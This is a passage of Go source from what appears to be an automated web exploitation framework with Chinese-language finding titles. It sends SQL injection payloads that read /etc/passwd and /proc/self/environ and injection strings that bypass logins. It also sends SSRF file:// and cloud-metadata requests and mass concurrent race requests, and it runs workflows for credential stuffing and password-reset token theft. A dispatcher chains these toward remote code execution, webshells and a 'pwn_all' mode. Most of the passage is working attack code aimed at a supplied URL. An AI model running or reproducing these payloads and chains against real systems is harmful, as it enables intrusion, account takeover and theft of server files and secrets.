	counts := map[int]int{}
	for _, r := range responses {
		if r.Status > 0 {
			statuses = append(statuses, r.Status)
			counts[r.Status]++
		}
	}
	for st, count := range counts {
		if st != blStatus && (st == 200 || st == 201 || st == 202 || st == 204) && count > 1 {
			return "status_differential", []string{fmt.Sprintf("%dx status %d (baseline: %d)", count, st, blStatus)}
		}
	}
	var lengths []int
	for _, r := range responses {
		if r.Length > 0 {
			lengths = append(lengths, r.Length)
		}
	}
	if len(lengths) > 0 {
		avg := 0.0
		for _, l := range lengths {
			avg += float64(l)
		}
		avg /= float64(len(lengths))
		variance := 0.0
		differs := false
		for _, l := range lengths {
			d := float64(l) - avg
			variance += d * d
			if absInt(l-blLen) > 50 {
				differs = true
			}
		}
		variance /= float64(len(lengths))
		if variance > 100 && differs {
			return "length_variance", []string{fmt.Sprintf("body-length variance=%.0f (baseline=%d)", variance, blLen)}
		}
	}
	var successBodies []string
	seen := map[string]bool{}
	for _, r := range responses {
		if r.Status == 200 || r.Status == 201 {
			successBodies = append(successBodies, r.Body)
			seen[r.Body] = true
		}
	}
	if len(successBodies) >= 2 && len(seen) > 1 {
		return "body_differential", []string{fmt.Sprintf("race responses differ: %dB vs %dB", len(successBodies[0]), len(successBodies[1]))}
	}
	for _, r := range responses {
		if r.Body != "" && blBody != "" && r.Body != blBody && containsSuccessKeyword(r.Body) {
			return "duplicate_success", []string{fmt.Sprintf("duplicate success keyword at %.0fms", r.Elapsed)}
		}
	}
	return "", nil
}

func raceTestEndpoint(ctx context.Context, s *httpSession, rawURL, param string, post bool, data map[string]any, concurrency, rounds int) map[string]any {
	result := map[string]any{
		"vulnerable":     false,
		"type":           "",
		"evidence":       []string{},
		"race_window_ms": []float64{},
		"responses":      []map[string]any{},
		"rounds_tested":  0,
	}
	concurrency = clampInt(concurrency, 2, 100)
	rounds = clampInt(rounds, 1, 10)
	requestData := map[string]string{}
	for k, v := range data {
		requestData[k] = fmt.Sprint(v)
	}
	if _, ok := requestData[param]; !ok {
		requestData[param] = "1"
	}
	var baseline *httpResult
	if post {
		baseline = s.postForm(ctx, rawURL, requestData, nil)
	} else {
		u, err := buildURLParam(rawURL, param, requestData[param])
		if err != nil {
			return result
		}
		baseline = s.get(ctx, u, nil)
	}
	if !respOK(baseline) {
		return result
	}
	blStatus, blLen, blBody := baseline.Status, len(baseline.Body), baseline.Text
	var lastResponses []raceResponse
	for round := 0; round < rounds; round++ {
		responses := make([]raceResponse, concurrency)
		var wg sync.WaitGroup
		start := time.Now()
		for i := 0; i < concurrency; i++ {
			wg.Add(1)
			go func(idx int) {
				defer wg.Done()
				var r *httpResult
				if post {
					r = s.postForm(ctx, rawURL, requestData, nil)
				} else {
					u, err := buildURLParam(rawURL, param, requestData[param])
					if err != nil {
						responses[idx] = raceResponse{Index: idx}
						return
					}
					r = s.get(ctx, u, nil)
				}
				rr := raceResponse{Index: idx}
				if respOK(r) {
					rr.Status = r.Status
					rr.Length = len(r.Body)
					if len(r.Body) > 500 {
						rr.Body = r.Text[:500]
					} else {
						rr.Body = r.Text
					}
				}
				responses[idx] = rr
			}(i)
		}
		wg.Wait()
		elapsed := float64(time.Since(start).Microseconds()) / 1000.0
		for i := range responses {
			responses[i].Elapsed = elapsed
		}
		windows := result["race_window_ms"].([]float64)
		result["race_window_ms"] = append(windows, elapsed)
		lastResponses = responses
		typ, evidence := raceAnalyzeRound(responses, blStatus, blLen, blBody)
		if typ != "" {
			result["vulnerable"] = true
			result["type"] = typ
			evList := result["evidence"].([]string)
			evList = append(evList, fmt.Sprintf("round %d: %s", round+1, evidence[0]))
			result["evidence"] = evList
			result["rounds_tested"] = round + 1
			return result
		}
		result["rounds_tested"] = round + 1
	}
	summary := make([]map[string]any, 0, 5)
	for i, r := range lastResponses {
		if i >= 5 {
			break
		}
		summary = append(summary, map[string]any{"i": r.Index, "status": r.Status, "len": r.Length})
	}
	result["responses"] = summary
	return result
}

func raceMethodFor(rawURL string, post bool, data map[string]any) bool {
	if post || len(data) > 0 {
		return true
	}
	lower := strings.ToLower(rawURL)
	for _, k := range []string{"login", "register", "create", "submit", "order", "checkout"} {
		if strings.Contains(lower, k) {
			return true
		}
	}
	return false
}

func raceRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "q")
	post := args.boolv("post")
	data := postDataMap(args)
	methodPost := raceMethodFor(rawURL, post, data)
	concurrency := int(args.intv("concurrency", 20))
	rounds := int(args.intv("rounds", 3))
	out := raceTestEndpoint(ctx, s, rawURL, param, methodPost, data, concurrency, rounds)
	res := newResult("race", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["method"] = map[bool]string{true: http.MethodPost, false: http.MethodGet}[methodPost]
	res["type"] = out["type"]
	res["race_window_ms"] = out["race_window_ms"]
	res["responses"] = out["responses"]
	res["rounds_tested"] = out["rounds_tested"]
	ev := out["evidence"].([]string)
	res["evidence"] = ev
	if v, _ := out["vulnerable"].(bool); v {
		score := 0.55
		if out["type"] == "status_differential" {
			score = 0.65
		}
		addFinding(res, findingSpec{
			Type: "race_condition", Severity: "medium",
			Title: "条件竞争（并发请求出现状态/响应差异）",
			URL:   rawURL, Param: param,
			Evidence:        firstNonEmpty(ev...),
			ConfidenceScore: score,
			Details:         map[string]any{"type": out["type"], "race_window_ms": out["race_window_ms"]},
		})
	}
	return finishResult(res), nil
}

func raceProfileRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "q")
	post := args.boolv("post")
	data := postDataMap(args)
	methodPost := raceMethodFor(rawURL, post, data)
	rounds := int(args.intv("rounds", 1))
	var windows []map[string]any
	for _, conc := range []int{5, 10, 20, 50} {
		out := raceTestEndpoint(ctx, s, rawURL, param, methodPost, data, conc, rounds)
		if v, _ := out["vulnerable"].(bool); v {
			windows = append(windows, map[string]any{
				"concurrency": conc,
				"type":        out["type"],
				"evidence":    out["evidence"],
			})
			break
		}
	}
	res := newResult("race-profile", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["race_windows"] = windows
	res["windows_found"] = len(windows)
	for _, w := range windows {
		ev := ""
		if list, ok := w["evidence"].([]string); ok && len(list) > 0 {
			ev = list[0]
		}
		addFinding(res, findingSpec{
			Type: "race_window", Severity: "medium",
			Title: "检测到条件竞争窗口",
			URL:   rawURL, Param: param, Evidence: ev,
			ConfidenceScore: 0.6,
			Details:         map[string]any{"concurrency": w["concurrency"], "type": w["type"]},
		})
	}
	return finishResult(res), nil
}

// --- workflow tracer --------------------------------------------------------

func workflowTraceRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	traces := []map[string]any{}
	r := s.request(ctx, rawURL, reqOpts{Method: http.MethodGet, NoRedirects: true})
	trace := map[string]any{"step": 0, "action": "http_get", "url": rawURL, "status": 0, "length": 0}
	if respOK(r) {
		trace["status"] = r.Status
		trace["length"] = len(r.Body)
		if loc := r.header("Location"); loc != "" {
			trace["location"] = sanitizePreview(loc, 200)
		}
	}
	traces = append(traces, trace)
	if respOK(r) && r.Status >= 300 && r.Status < 400 {
		if loc := r.header("Location"); loc != "" {
			target := loc
			if u, perr := url.Parse(rawURL); perr == nil {
				if ref, rerr := u.Parse(loc); rerr == nil {
					target = ref.String()
				}
			}
			if _, verr := validateHTTPURL(target); verr == nil {
				r2 := s.request(ctx, target, reqOpts{Method: http.MethodGet, NoRedirects: true})
				step := map[string]any{"step": 1, "action": "http_get", "url": target, "status": 0, "length": 0}
				if respOK(r2) {
					step["status"] = r2.Status
					step["length"] = len(r2.Body)
				}
				traces = append(traces, step)
			}
		}
	}
	res := newResult("workflow-trace", rawURL)
	res["url"] = rawURL
	res["traces"] = traces
	return finishResult(res), nil
}

// --- deviation oracle -------------------------------------------------------

func deviationRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "q")
	post := args.boolv("post")
	data := postDataMap(args)
	origin, _ := originOf(rawURL)
	res := newResult("deviation", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["checks_run"] = []string{}
	run := []string{}
	base := s.get(ctx, rawURL, nil)

	// Method tampering on the target (and a few protected-looking paths).
	methodPaths := []string{rawURL}
	if origin != "" {
		methodPaths = append(methodPaths, joinOrigin(origin, "/admin"), joinOrigin(origin, "/api/user/me"))
	}
	doneMethod := false
	for _, target := range methodPaths {
		for _, method := range []string{http.MethodPut, http.MethodPatch, http.MethodDelete} {
			r := s.request(ctx, target, reqOpts{Method: method, JSON: map[string]any{"test": "aimy"}})
			if !respOK(r) || (r.Status != 200 && r.Status != 201 && r.Status != 204) {
				continue
			}
			if base != nil && respOK(base) && r.Status == base.Status && bodySimilarity(base.Text, r.Text) > 0.97 && len(r.Body) > 0 {
				continue
			}
			addFinding(res, findingSpec{
				Type: "method_tamper", Severity: "medium",
				Title: "HTTP 方法篡改被接受",
				URL:   target, Payload: method, Evidence: fmt.Sprintf("%s %s 返回 %d", method, target, r.Status),
				ConfidenceScore: 0.45,
			})
			doneMethod = true
			break
		}
		if doneMethod {
			break
		}
	}
	run = append(run, "method_tamper")

	if specs := idorChainSpecs(ctx, s, rawURL); len(specs) > 0 {
		addSpecs(res, specs)
	}
	run = append(run, "idor_chain")

	if specs, _ := massAssignmentSpecs(ctx, s, rawURL); len(specs) > 0 {
		addSpecs(res, specs)
	}
	run = append(run, "mass_assignment")

	cRes := newResult("constraint", rawURL)
	if _, specs := analyzeConstraints(ctx, s, rawURL, param, post, data, cRes); len(specs) > 0 {
		addSpecs(res, specs)
	}
	run = append(run, "constraint_break")

	// State replay: identical request should not produce a state-changing redirect/body change.
	r1 := s.request(ctx, rawURL, reqOpts{Method: http.MethodGet, NoRedirects: true})
	r2 := s.request(ctx, rawURL, reqOpts{Method: http.MethodGet, NoRedirects: true})
	if respOK(r1) && respOK(r2) && r1.Status == r2.Status && bodyDigest(r1) != bodyDigest(r2) &&
		!strings.Contains(strings.ToLower(r1.header("Cache-Control")), "no-store") && len(r1.Body) > 0 {
		addEvidence(res, "重复 GET 响应不同（可能存在状态/随机令牌变化）", 0.2)
	}
	run = append(run, "state_replay")

	res["checks_run"] = run
	res["total"] = len(resultFindingsList(res))
	return finishResult(res), nil
}

func constraintRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "q")
	post := args.boolv("post")
	data := postDataMap(args)
	res := newResult("constraint", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	_, specs := analyzeConstraints(ctx, s, rawURL, param, post, data, res)
	addSpecs(res, specs)
	return finishResult(res), nil
}

// --- verify -----------------------------------------------------------------

func verifyRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "id")
	vulnType := strings.ToLower(strings.TrimSpace(args.str("vuln_type", "")))
	if vulnType == "" {
		return nil, invalidArgs("缺少必填参数 vuln_type")
	}
	scanArgs := withCallArgs(args, map[string]any{"url": rawURL, "param": param})
	scannerResult, serr := runClassScanner(ctx, vulnType, scanArgs)
	if serr != nil {
		return nil, serr
	}
	verified := resultVulnerable(scannerResult)
	score := resultScore(scannerResult)
	methodsTried := []string{"scanner"}
	methodsSucceeded := []string{}
	if verified {
		methodsSucceeded = append(methodsSucceeded, "scanner")
	}
	evidence := resultEvidenceList(scannerResult)
	if len(evidence) > 5 {
		evidence = evidence[:5]
	}
	out := map[string]any{
		"tool":              "verify",
		"url":               rawURL,
		"param":             param,
		"vuln_type":         vulnType,
		"confirmed":         verified,
		"confidence":        score,
		"methods_tried":     methodsTried,
		"methods_succeeded": methodsSucceeded,
		"evidence":          evidence,
		"details":           scannerResult,
	}
	if !verified {
		out["confidence"] = 0.0
	}
	return out, nil
}

// --- cross validation chains ------------------------------------------------

func crossValidatePayloads(ctx context.Context, s *httpSession, rawURL, param string, post bool, data map[string]any, payloads []string, check func(r *httpResult, baseline *httpResult) (bool, string)) (*httpResult, string, string, *httpResult) {
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if base == nil || base.Err != nil {
		base = &httpResult{}
	}
	for _, payload := range payloads {
		r := sendProbe(ctx, s, rawURL, param, payload, post, data)
		if !respOK(r) {
			continue
		}
		if ok, ev := check(r, base); ok {
			return r, payload, ev, base
		}
	}
	return nil, "", "", base
}

func chainSqliLfiRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "q")
	post := args.boolv("post")
	data := postDataMap(args)
	payloads := []string{
		`' UNION SELECT LOAD_FILE('/etc/passwd')-- -`,
		`' UNION SELECT 1,LOAD_FILE('/etc/passwd')-- -`,
		`' UNION SELECT 1,2,LOAD_FILE('/etc/passwd')-- -`,
		`1' AND LOAD_FILE('/etc/passwd') IS NOT NULL-- -`,
		`' UNION SELECT LOAD_FILE('/etc/issue')-- -`,
		`' UNION SELECT LOAD_FILE('/proc/self/environ')-- -`,
	}
	baseHasPasswd := false
	r, payload, ev, base := crossValidatePayloads(ctx, s, rawURL, param, post, data, payloads, func(r *httpResult, base *httpResult) (bool, string) {
		if base == nil || len(base.Body) == 0 {
			// baseline unknown; still accept strong signature
		}
		body := r.Text
		hit := strings.Contains(body, "root:x:0:0") || strings.Contains(body, "nobody:x:") ||
			strings.Contains(body, "root:*:0:0") || strings.Contains(body, "[fonts]")
		if base != nil && hit && (strings.Contains(base.Text, "root:x:0:0") || strings.Contains(base.Text, "[fonts]")) {
			baseHasPasswd = true
			return false, ""
		}
		if hit {
			return true, "SQLi LOAD_FILE 回显文件内容: " + sanitizePreview(body, 120)
		}
		return false, ""
	})
	_ = baseHasPasswd
	res := newResult("chain-sqli-lfi", rawURL)
	res["url"] = rawURL
	res["param"] = param
	res["validated"] = r != nil
	res["method"] = "cross_validation"
	if r != nil {
		res["payload"] = payload
		res["confidence_score"] = 0.9
		res["confidence"] = "confirmed"
		addFinding(res, findingSpec{
			Type: "sqli_lfi", Severity: "high",
			Title: "SQLi + LFI 交叉验证（LOAD_FILE 读取成功）",
			URL:   rawURL, Param: param, Payload: payload, Evidence: ev,
			ConfidenceScore: 0.9,
		})
	} else {
		res["confidence_score"] = 0.0
		res["confidence"] = "low"
		if base != nil && base.Err == nil && base.Status == 0 {
			res["error"] = "目标不可达"
		}
	}
	return finishResult(res), nil
}

func chainSsrfLfiRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "url")
	post := args.boolv("post")
	data := postDataMap(args)
	payloads := []string{
		"file:///etc/passwd", "file:///etc/issue", "file:///etc/hosts",
		"file:///proc/self/environ", "file:///c:/windows/win.ini",
	}
	r, payload, ev, _ := crossValidatePayloads(ctx, s, rawURL, param, post, data, payloads, func(r *httpResult, base *httpResult) (bool, string) {
		if len(r.Body) <= 30 {
			return false, ""
		}
		body := r.Text
		baseBody := ""
		if base != nil {
			baseBody = base.Text
		}
		for _, sig := range []string{"root:x:0:0", "root:*:0:0", "[fonts]", "PATH=", "localhost"} {
			if strings.Contains(body, sig) && !strings.Contains(baseBody, sig) {
				return true, "SSRF file:// 读取回显: " + sanitizePreview(body, 120)
			}
		}
		return false, ""
	})
	res := newResult("chain-ssrf-lfi", rawURL)
	res["url"] = rawURL
	res["param"] = param
	res["validated"] = r != nil
	res["method"] = "cross_validation"
	if r != nil {
		res["payload"] = payload
		addFinding(res, findingSpec{
			Type: "ssrf_lfi", Severity: "high",
			Title: "SSRF + LFI 交叉验证（file:// 读取成功）",
			URL:   rawURL, Param: param, Payload: payload, Evidence: ev,
			ConfidenceScore: 0.85,
		})
	} else {
		res["confidence_score"] = 0.0
		res["confidence"] = "low"
	}
	return finishResult(res), nil
}

func chainSqliAuthRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "username")
	post := args.boolv("post")
	if len(postDataMap(args)) > 0 {
		post = true
	}
	data := postDataMap(args)
	payloads := []string{
		`' OR '1'='1' --`, `' OR 1=1 --`, `admin' --`, `admin' OR '1'='1`,
		`' OR '1'='1' #`, `" OR "1"="1" --`, `' OR 1=1-- -`,
	}
	r, payload, ev, _ := crossValidatePayloads(ctx, s, rawURL, param, post, data, payloads, func(r *httpResult, base *httpResult) (bool, string) {
		if r.Status != 200 || len(r.Body) <= 100 {
			return false, ""
		}
		body := strings.ToLower(r.Text)
		if containsAny(body, "password", "login", "sign in", "invalid", "incorrect", "failed") {
			return false, ""
		}
		if base != nil && base.Status == r.Status && bodySimilarity(base.Text, r.Text) > 0.98 {
			return false, ""
		}
		if base != nil && base.Status == 200 {
			// SPA login shells often include "login"; keyword check above already filters.
		}
		return true, "SQLi 认证绕过返回 200 且不含登录失败关键字"
	})
	res := newResult("chain-sqli-auth", rawURL)
	res["url"] = rawURL
	res["param"] = param
	res["validated"] = r != nil
	res["method"] = "cross_validation"
	if r != nil {
		res["payload"] = payload
		addFinding(res, findingSpec{
			Type: "sqli_auth_bypass", Severity: "high",
			Title: "SQLi + 认证绕过交叉验证",
			URL:   rawURL, Param: param, Payload: payload, Evidence: ev,
			ConfidenceScore: 0.75,
		})
	} else {
		res["confidence_score"] = 0.0
		res["confidence"] = "low"
	}
	return finishResult(res), nil
}

// --- chain engine -----------------------------------------------------------

func debugAbuseRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	origin, err := originOf(rawURL)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	res := newResult("debug-abuse", rawURL)
	res["url"] = rawURL
	base := s.get(ctx, rawURL, nil)
	paths := []string{
		"/actuator", "/actuator/env", "/actuator/heapdump", "/actuator/health",
		"/env", "/debug/pprof/", "/debug/vars", "/server-status", "/console",
		"/phpinfo.php", "/__debug__", "/_debug",
	}
	patterns := []string{"spring", "actuator", "java", "heapdump", "goroutine", "phpinfo", "server-status", "environment", "profiler", "db_password", "secret"}
	found := false
	for _, p := range paths {
		target := joinOrigin(origin, p)
		r := s.request(ctx, target, reqOpts{Method: http.MethodGet, NoRedirects: true})
		if !respOK(r) || r.Status != 200 || len(r.Body) < 20 {
			continue
		}
		if base != nil && respOK(base) && bodySimilarity(base.Text, r.Text) > 0.97 {
			continue
		}
		lower := strings.ToLower(r.Text)
		matched := ""
		for _, pat := range patterns {
			if strings.Contains(lower, pat) {
				matched = pat
				break
			}
		}
		if matched == "" {
			continue
		}
		addFinding(res, findingSpec{
			Type: "debug_abuse", Severity: "medium",
			Title: "调试/管理端点暴露",
			URL:   target, Evidence: fmt.Sprintf("GET %s 返回 200 且包含 %q", p, matched),
			ConfidenceScore: 0.6,
			Details:         map[string]any{"preview": respPreview(r, 120)},
		})
		found = true
		if len(resultFindingsList(res)) >= 3 {
			break
		}
	}
	_ = found
	return finishResult(res), nil
}

func chainSubResultSummary(name string, nameOut string, v any, err error) (map[string]any, bool) {
	entry := map[string]any{"name": name, "success": false, "findings_count": 0, "confidence_score": 0.0}
	if err != nil {
		entry["error"] = err.Error()
		return entry, false
	}
	m, ok := v.(map[string]any)
	if !ok {
		return entry, false
	}
	vuln := resultVulnerable(m)
	entry["success"] = vuln
	entry["findings_count"] = len(resultFindingsList(m))
	entry["confidence_score"] = resultScore(m)
	if ev := resultEvidenceList(m); len(ev) > 0 {
		limit := 3
		if len(ev) < limit {
			limit = len(ev)
		}
		entry["evidence"] = ev[:limit]
	}
	entry["result"] = m
	return entry, vuln
}

func chainRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	chainName := strings.TrimSpace(args.str("chain", "full_chain"))
	validChains := map[string]bool{
		"ssrf_to_rce": true, "ssrf_to_pwn": true, "ssrf_cloud_pwn": true, "lfi_to_rce": true,
		"lfi_auto_webshell": true, "lfi_to_ssh": true, "sqli_to_rce": true, "sqli_to_data": true,
		"xss_to_hijack": true, "xss_to_cred": true, "auth_bypass_to_pwn": true,
		"deser_to_rce": true, "debug_abuse": true, "pwn_all": true, "full_chain": true,
	}
	if !validChains[chainName] {
		return nil, invalidArgs("未知利用链: " + chainName)
	}
	res := newResult("chain", rawURL)
	res["url"] = rawURL
	res["chain"] = chainName
	chains := []map[string]any{}
	overall := false
	addChain := func(entry map[string]any, ok bool) {
		chains = append(chains, entry)
		if ok {
			overall = true
			addFinding(res, findingSpec{
				Type: "chain_" + fmt.Sprint(entry["name"]), Severity: "high",
				Title: "利用链成功: " + fmt.Sprint(entry["name"]),
				URL:   rawURL, Evidence: firstNonEmpty(resultEvidenceListEntry(entry)...),
				ConfidenceScore: 0.7,
			})
		}
	}
	runOne := func(name string, fn func() (any, error)) {
		v, cerr := fn()
		entry, ok := chainSubResultSummary(name, name, v, cerr)
		addChain(entry, ok)
	}
	scanArgs := withCallArgs(args, map[string]any{"url": rawURL})
	switch chainName {
	case "ssrf_to_pwn", "ssrf_cloud_pwn", "ssrf_to_rce":
		runOne(chainName, func() (any, error) {
			return ssrfPwnScan(ctx, withCallArgs(scanArgs, map[string]any{"param": args.str("param", "url")}))
		})
	case "lfi_to_rce", "lfi_auto_webshell", "lfi_to_ssh":
		runOne(chainName, func() (any, error) {
			return lfiScan(ctx, withCallArgs(scanArgs, map[string]any{"param": args.str("param", "file")}))
		})
	case "sqli_to_data":
		runOne(chainName, func() (any, error) {
			return sqliWeaponizeRun(ctx, withCallArgs(scanArgs, map[string]any{"param": args.str("param", "id")}))
		})
	case "sqli_to_rce":
		runOne(chainName, func() (any, error) {
			return sqliRceRun(ctx, withCallArgs(scanArgs, map[string]any{"param": args.str("param", "id")}))
		})
	case "xss_to_hijack", "xss_to_cred":
		runOne(chainName, func() (any, error) {
			return xssScan(ctx, withCallArgs(scanArgs, map[string]any{"param": args.str("param", "q")}))
		})
	case "auth_bypass_to_pwn":
		runOne(chainName, func() (any, error) {
			return authBypassRun(ctx, withCallArgs(scanArgs, map[string]any{"param": args.str("param", "id")}))
		})
	case "deser_to_rce":
		runOne(chainName, func() (any, error) {
			return deserScan(ctx, withCallArgs(scanArgs, map[string]any{"param": args.str("param", "")}))
		})
	case "debug_abuse":
		runOne(chainName, func() (any, error) { return debugAbuseRun(ctx, args) })
	case "pwn_all", "full_chain":
		// Run initial detectors; only fire applicable chains (always auth/debug probes).
		type det struct {
			name   string
			class  string
			param  string
			chain  string
			useArg bool
		}
		dets := []det{
			{"sqli", "sqli", args.str("param", "id"), "sqli_to_data", true},
			{"xss", "xss", args.str("param", "q"), "xss_to_hijack", true},
			{"ssrf", "ssrf", args.str("param", "url"), "ssrf_to_pwn", true},
			{"lfi", "lfi", args.str("param", "file"), "lfi_to_rce", true},
			{"deser", "deser", args.str("param", ""), "deser_to_rce", true},
		}
		for _, d := range dets {
			sArgs := withCallArgs(scanArgs, map[string]any{"param": d.param})
			r, derr := runClassScanner(ctx, d.class, sArgs)
			if derr != nil {
				continue
			}
			if resultVulnerable(r) {
				entry := map[string]any{
					"name": d.chain, "detector": d.name, "success": true,
					"findings_count":   len(resultFindingsList(r)),
					"confidence_score": resultScore(r),
				}
				addChain(entry, true)
			}
		}
		runOne("auth_bypass_to_pwn", func() (any, error) {
			return authBypassRun(ctx, withCallArgs(scanArgs, map[string]any{"param": args.str("param", "id")}))
		})
		runOne("debug_abuse", func() (any, error) { return debugAbuseRun(ctx, args) })
	}
	res["chains"] = chains
	res["overall_success"] = overall
	return finishResult(res), nil
}

func resultEvidenceListEntry(entry map[string]any) []string {
	switch v := entry["evidence"].(type) {
	case []string:
		return v
	case []any:
		out := make([]string, 0, len(v))
		for _, x := range v {
			if s, ok := x.(string); ok {
				out = append(out, s)
			}
		}
		return out
	}
	return nil
}

// --- workflow executor ------------------------------------------------------

type wfCondition struct {
	Operator string `json:"operator"`
	Key      string `json:"key"`
	Value    any    `json:"value"`
}

type wfStep struct {
	Name       string         `json:"name"`
	Action     string         `json:"action"`
	Params     map[string]any `json:"params"`
	Condition  *wfCondition   `json:"condition"`
	Retry      int            `json:"retry"`
	RetryDelay float64        `json:"retry_delay"`
}

type wfDef struct {
	Name  string   `json:"name"`
	Steps []wfStep `json:"steps"`
}

var reWorkflowVar = regexp.MustCompile(`\{\{\s*([A-Za-z0-9_]+)\s*\}\}`)

func interpolateString(in string, vars map[string]string) string {
	return reWorkflowVar.ReplaceAllStringFunc(in, func(match string) string {
		m := reWorkflowVar.FindStringSubmatch(match)
		if len(m) < 2 {
			return ""
		}
		if v, ok := vars[m[1]]; ok {
			return v
		}
		return ""
	})
}

func interpolateValue(in any, vars map[string]string) any {
	switch t := in.(type) {
	case string:
		return interpolateString(t, vars)
	case map[string]any:
		out := map[string]any{}
		for k, v := range t {
			out[k] = interpolateValue(v, vars)
		}
		return out
	case []any:
		out := make([]any, 0, len(t))
		for _, v := range t {
			out = append(out, interpolateValue(v, vars))
		}
		return out
	default:
		return in
	}
}

func evalWfCondition(cond *wfCondition, vars map[string]string) (bool, error) {
	if cond == nil {
		return true, nil
	}
	actual := vars[cond.Key]
	if actual == "" {
		if v, ok := vars["attempt_"+cond.Key]; ok {
			actual = v
		}
	}
	expected := fmt.Sprint(cond.Value)
	switch strings.ToLower(cond.Operator) {
	case "", "eq":
		return actual == expected, nil
	case "ne":
		return actual != expected, nil
	case "gt", "lt":
		a, err1 := strconv.ParseFloat(actual, 64)
		b, err2 := strconv.ParseFloat(expected, 64)
		if err1 != nil || err2 != nil {
			return false, invalidArgs("条件比较需要数值")
		}
		if strings.ToLower(cond.Operator) == "gt" {
			return a > b, nil
		}
		return a < b, nil
	case "contains":
		return strings.Contains(actual, expected), nil
	case "regex":
		if len(expected) > 512 {
			return false, invalidArgs("正则过长")
		}
		re, err := regexp.Compile(expected)
		if err != nil {
			return false, invalidArgs("正则无效")
		}
		return re.MatchString(actual), nil
	}
	return false, invalidArgs("未知条件操作符: " + cond.Operator)
}

func builtinWorkflows() map[string]wfDef {
	return map[string]wfDef{
		"login_and_extract": {
			Name: "login_and_extract",
			Steps: []wfStep{
				{Name: "get_login", Action: "http_get", Params: map[string]any{"url": "{{target}}/login"}},
				{Name: "login", Action: "http_post", Params: map[string]any{"url": "{{target}}/login", "data": map[string]any{"username": "{{username}}", "password": "{{password}}"}}},
				{Name: "extract_session", Action: "extract_session", Params: map[string]any{"url": "{{target}}/profile"}},
			},
		},
		"sqli_extract_data": {
			Name: "sqli_extract_data",
			Steps: []wfStep{
				{Name: "probe", Action: "http_get", Params: map[string]any{"url": "{{target}}/page?id={{payload}}"}},
				{Name: "union_version", Action: "http_get", Params: map[string]any{"url": "{{target}}/page?id=1%27+UNION+SELECT+@@version--"}},
			},
		},
		"ssrf_to_internal": {
			Name: "ssrf_to_internal",
			Steps: []wfStep{
				{Name: "metadata", Action: "http_get", Params: map[string]any{"url": "{{target}}/fetch?url=http://169.254.169.254/latest/meta-data/"}},
			},
		},
		"credential_stuffing": {
			Name: "credential_stuffing",
			Steps: []wfStep{
				{Name: "login", Action: "http_post", Params: map[string]any{"url": "{{target}}/login", "data": map[string]any{"username": "{{username}}", "password": "{{password}}"}}},
				{Name: "check_success", Action: "http_get", Params: map[string]any{"url": "{{target}}/dashboard"}, Condition: &wfCondition{Operator: "ne", Key: "attempt_login", Value: "401"}},
			},
		},
		"multi_factor_auth": {
			Name: "multi_factor_auth",
			Steps: []wfStep{
				{Name: "submit_otp", Action: "http_post", Params: map[string]any{"url": "{{target}}/2fa", "data": map[string]any{"code": "{{code}}"}}},
			},
		},
		"password_reset_chain": {
			Name: "password_reset_chain",
			Steps: []wfStep{
				{Name: "request_reset", Action: "http_post", Params: map[string]any{"url": "{{target}}/reset", "data": map[string]any{"email": "{{email}}"}}},
				{Name: "extract_token", Action: "http_get", Params: map[string]any{"url": "{{target}}/reset/token"}},
				{Name: "confirm_reset", Action: "http_post", Params: map[string]any{"url": "{{target}}/reset/confirm", "data": map[string]any{"token": "{{token}}", "password": "{{password}}"}}},
			},
		},
	}
}

func extractTokenFromBody(body string) string {
	re := regexp.MustCompile(`(?i)"(?:token|reset_token|resetToken)"\s*:\s*"([^"]{4,512})"`)
	if m := re.FindStringSubmatch(body); len(m) > 1 {
		return m[1]
	}
	if m := regexp.MustCompile(`(?i)token=([A-Za-z0-9._\-%]{4,512})`).FindStringSubmatch(body); len(m) > 1 {
		return m[1]
	}
	return ""
}

func loadWorkflowDef(name string) (wfDef, error) {
	builtins := builtinWorkflows()
	if def, ok := builtins[name]; ok {
		return def, nil
	}
	// File path (confined to AIMY_TOOLS_FILE_ROOT).
	if len(name) > 4096 || strings.ContainsAny(name, "\r\n") {
		return wfDef{}, invalidArgs("工作流名称无效")
	}
	data, err := readSafeFile(name, 1<<20)
	if err != nil {
		return wfDef{}, invalidArgs("未知工作流或文件不可读")
	}
	var def wfDef
	if err := json.Unmarshal(data, &def); err != nil {
		var wrapper struct {
			Name  string   `json:"name"`
			Steps []wfStep `json:"steps"`
		}
